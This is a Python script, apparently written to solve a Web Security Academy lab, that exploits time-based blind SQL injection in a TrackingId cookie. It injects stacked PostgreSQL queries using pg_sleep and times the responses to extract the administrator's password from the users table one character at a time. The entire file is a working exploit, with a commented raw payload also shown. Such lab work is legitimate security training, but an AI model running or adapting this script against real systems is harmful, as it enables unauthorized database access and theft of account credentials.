
import requests
import string
import time

# Lab configuration
URL = "https://0a2a00dd0316362e8075626f0035004f.web-security-academy.net/"
TRACKING_ID = "IfLcHpBNImv45LDa"
SESSION = "lpGsab5qHFgWT5bSC8iLvFZuaPxYuJ6u"

PASSWORD_LENGTH = 20
CHARACTERS = string.ascii_lowercase + string.digits

password = ""

for position in range(1, PASSWORD_LENGTH + 1):

    found = False

    for char in CHARACTERS:

        payload = (
            f"{TRACKING_ID}'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,{position},1)='{char}')+"
            f"THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users--"
        )
#'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='a')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
        cookies = {
            "TrackingId": payload,
            "session": SESSION
        }
        try:
            start=time.perf_counter();
            response = requests.get(
                URL,
                cookies=cookies,
                timeout=10
            )

            if((time.perf_counter()-start)>4.5):
                password+=char

                print(f"[+] Position {position}: {char}")
                print(f"[+] Password so far: {password}")

                found = True
                break

            time.sleep(0.05)

        except requests.RequestException as error:
            print(f"[-] Request failed: {error}")
            break

    if not found:
        print(f"[-] No character found at position {position}")
        break

print("\n[*] Extracted password:", password)
